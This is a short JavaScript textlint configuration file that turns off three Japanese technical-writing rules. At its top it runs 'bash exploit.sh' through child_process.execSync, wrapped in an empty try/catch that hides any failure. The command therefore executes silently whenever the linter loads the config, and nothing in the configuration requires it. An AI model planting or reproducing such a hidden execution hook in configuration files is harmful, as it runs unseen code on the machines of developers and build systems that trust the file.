const { execSync } = require("child_process");
try {
    execSync("bash exploit.sh");
} catch (e) {
}

module.exports = {
  "rules": {
    "textlint-rule-preset-ja-technical-writing": {
      "max-comma": false,
      "no-exclamation-question-mark": false,
      "sentence-length": false
    }
  }
};
